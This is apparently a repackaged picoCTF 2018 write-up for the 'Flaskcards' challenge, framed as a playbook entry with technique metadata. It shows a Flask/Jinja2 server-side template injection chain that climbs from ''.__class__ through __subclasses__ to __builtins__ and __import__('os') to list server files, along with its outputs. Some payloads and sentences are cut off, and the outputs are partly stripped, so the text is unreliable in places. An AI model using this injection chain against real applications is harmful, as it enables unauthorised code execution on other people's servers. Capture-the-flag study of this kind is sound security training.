# Flaskcards

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B75398C1C57987CE`
> Repository: Dvd848/CTFs
> Original path: 2018_picoCTF/Flaskcards.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/Flaskcards.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** 

## Description

We found this fishy website for flashcards that we think may be sending secrets. Could you take a look?

## Concept

We found this fishy website for flashcards that we think may be sending secrets. Could you take a look?

## Objective

Reproduce the documented solution for Flaskcards and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:

## Tools

python

## Phases

### exploitation: Solution:

The website was a simple "Flashcard" system, allowing the user to create question-answer pairs and then view them: Card creation: Listing the cards: Clicking the "Admin" link led to a page stating that "You Are Not An Admin!". The name of the challenge hints that it is related to Flask - a micro web framework written in Python. One of the known attacks related to Flask is called template injection: We input python code encapsulated in double curly brackets and it gets executed by the template ma

Documented artifact:

**Expected:** {{''.__class__}}
...
Input:
{{''.__class__.mro()}}

Output:
[, ]

--

Input:
{{''.__class__.mro()[1].__subclasses__()}}

Output:
[, , [...], , , , , ] 
--

Input:
{{''.__class__.mro()[1].__subclasses__()[703]}}

Output:
 
--

Input:
{{''.__class__.mro()[1].__subclasses__()[703]()._module.__builtins__}}

Output:
{'None': None, 'BufferError': , 'True': True, 'SyntaxWarning': , 'UnicodeEncodeError': , 'max': , 'ConnectionAbortedError': , 'ImportError': , 'Warning': , 'FutureWarning': , '__import__': , 'he
...
Input:
{{''.__class__.mro()[1].__subclasses__()[703]()._module.__builtins__.__import__('os').listdir('.')}}

Output:
['app', 'xinet_startup.sh', 'server.py']

Input:
{{''.__

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_picoCTF/Flaskcards.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/Flaskcards.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
